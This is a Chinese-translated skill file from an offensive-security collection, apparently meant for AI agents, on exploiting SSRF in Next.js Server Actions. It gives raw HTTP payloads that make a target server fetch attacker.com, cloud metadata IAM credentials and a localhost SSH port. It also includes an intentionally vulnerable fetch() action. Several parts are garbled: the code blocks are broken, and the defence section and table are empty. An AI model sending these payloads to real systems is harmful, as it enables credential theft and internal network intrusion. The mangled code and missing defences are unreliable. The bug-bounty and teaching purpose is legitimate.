---
name: ssrf-nextjs-server-actions
title: 通过 Next.js Server Actions 的 SSRF
description: 识别并利用 Next.js 应用中的服务端请求伪造（SSRF）漏洞，特别关注在服务端抓取用户可控 URL 的不安全 Server Actions 或 API 路由。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [ssrf, nextjs, web-security, bug-hunting, server-actions, react]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/ssrf-nextjs-server-actions/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 通过 Next.js Server Actions 的 SSRF

## 使用场景
- 当审计使用 Next.js（React 框架）构建、采用 Server Actions 或自定义 API 路由（`/pages/api` 或 `/app/api`）的现代 Web 应用时。
- 用于演示在服务端基于用户输入抓取外部数据如何导致 SSRF，从而访问内网或云元数据。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别 Server Actions

```text
# 概念：Next.js Server Actions ```

### 阶段 2：分析请求 Payload（黑盒）

```http
# POST / HTTP/1.1
Host: target.com
Content-Type: text/plain;charset=UTF-8
Next-Action: xxxxxxxx

[{"url": "https://attacker.com/image.png"}]
```

### 阶段 3：代码审查（白盒 —— 若可得）

```javascript
# Sink: fetch() 'use server'

export async function fetchPreview(url) {
  // VULNERABLE const res = await fetch(url);
  const data = await res.text();
  return { preview: data.substring(0, 100) };
}
```

### 阶段 4：利用

```http
# POST / HTTP/1.1
Host: target.com
Content-Type: text/plain;charset=UTF-8
Next-Action: xxxxxxxx

[{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}]

# POST / HTTP/1.1
Host: target.com
Content-Type: text/plain;charset=UTF-8
Next-Action: xxxxxxxx

[{"url": "http://127.0.0.1:22"}]
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Monitor Next-Action ] --> B{Accepts URL Input ]}
    B -->|Yes| C[Test internal ]
    B -->|No| D[Test parameter ]
    C --> E[Exfiltrate ]
```


## 🔵 蓝队检测与防御
- **URL 允许列表**：- **SSRF 防护（网络层）**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Ssrf Nextjs Server Actions — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[SSRF](https://portswigger.net/web-security/ssrf)
- Next.js Security：[Server Actions 安全](https://nextjs.org/docs/app/building-your-application/data-fetching/server-actions-and-mutations#security)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/ssrf-nextjs-server-actions/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
